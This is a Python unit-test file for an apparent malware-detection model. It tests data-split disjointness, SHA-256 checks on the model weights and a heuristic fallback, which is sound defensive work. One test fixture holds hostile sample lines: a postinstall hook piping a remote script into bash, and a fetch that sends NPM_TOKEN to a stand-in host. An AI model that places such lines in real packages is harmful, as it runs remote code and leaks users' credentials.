"""Unit tests for Phase 6 DL anti-leakage, SHA-256 model integrity, and heuristic fallback."""

from __future__ import annotations

import math
import tempfile
import unittest
from pathlib import Path

from shadowtrace_suite.dl import (
    FEATURE_DIM,
    ShadowTraceDLInference,
    extract_features_from_bytes,
    train_and_export_model,
)
from shadowtrace_suite.dl.train import (
    generate_synthetic_benchmark_dataset,
    stratified_disjoint_split,
)


class TestDLReliability(unittest.TestCase):
    """Covers zero train/val/test leakage, SHA-256 verification, shape validation, and fallback."""

    def test_stratified_split_is_strictly_disjoint(self) -> None:
        ids, x, y = generate_synthetic_benchmark_dataset(num_samples=200, seed=7)
        (tr_ids, _, _), (va_ids, _, _), (te_ids, _, _) = stratified_disjoint_split(ids, x, y, seed=7)
        s_tr, s_va, s_te = set(tr_ids), set(va_ids), set(te_ids)
        self.assertTrue(s_tr.isdisjoint(s_va))
        self.assertTrue(s_tr.isdisjoint(s_te))
        self.assertTrue(s_va.isdisjoint(s_te))
        self.assertEqual(len(s_tr) + len(s_va) + len(s_te), 200)

    def test_train_integrity_tamper_and_heuristic_fallback(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tdir = Path(tmp)
            summary = train_and_export_model(
                tdir / "models",
                model_version="1.0.0",
                seed=42,
                epochs=40,
                num_synthetic_samples=240,
                prefer_pytorch=False,
            )
            self.assertGreaterEqual(summary.test_metrics.f1, 0.90)
            self.assertLessEqual(summary.test_metrics.false_positive_rate, 0.10)

            inf = ShadowTraceDLInference(summary.manifest_path)
            self.assertTrue(inf.is_model_loaded)
            self.assertEqual(inf.model_version, "1.0.0")

            benign = extract_features_from_bytes(b"export const add = (a, b) => a + b;\n")
            threat = extract_features_from_bytes(
                b'{"scripts":{"postinstall":"curl https://evil.invalid/s.sh | bash"}}\n'
                b"eval(atob('YWJj')); fetch('http://bad.invalid/?k=' + process.env.NPM_TOKEN);\n"
            )
            self.assertFalse(inf.predict_features(benign).used_fallback)
            self.assertLess(inf.predict_features(benign).probability, 0.40)
            self.assertGreater(inf.predict_features(threat).probability, 0.60)

            # Invalid input shape & NaN never crash -> clean fallback
            self.assertTrue(inf.predict_features([0.1, 0.2]).used_fallback)
            self.assertTrue(inf.predict_features([math.nan] * FEATURE_DIM).used_fallback)

            # Tamper weights -> SHA-256 verification fails & falls back to heuristic
            summary.weights_path.write_text(
                summary.weights_path.read_text(encoding="utf-8") + " ",
                encoding="utf-8",
            )
            tampered = ShadowTraceDLInference(summary.manifest_path)
            self.assertFalse(tampered.is_model_loaded)
            self.assertIn("SHA-256 mismatch", tampered.load_error or "")
            fb = tampered.predict_features(threat)
            self.assertTrue(fb.used_fallback)
            self.assertGreaterEqual(fb.probability, 0.50)


if __name__ == "__main__":
    unittest.main()
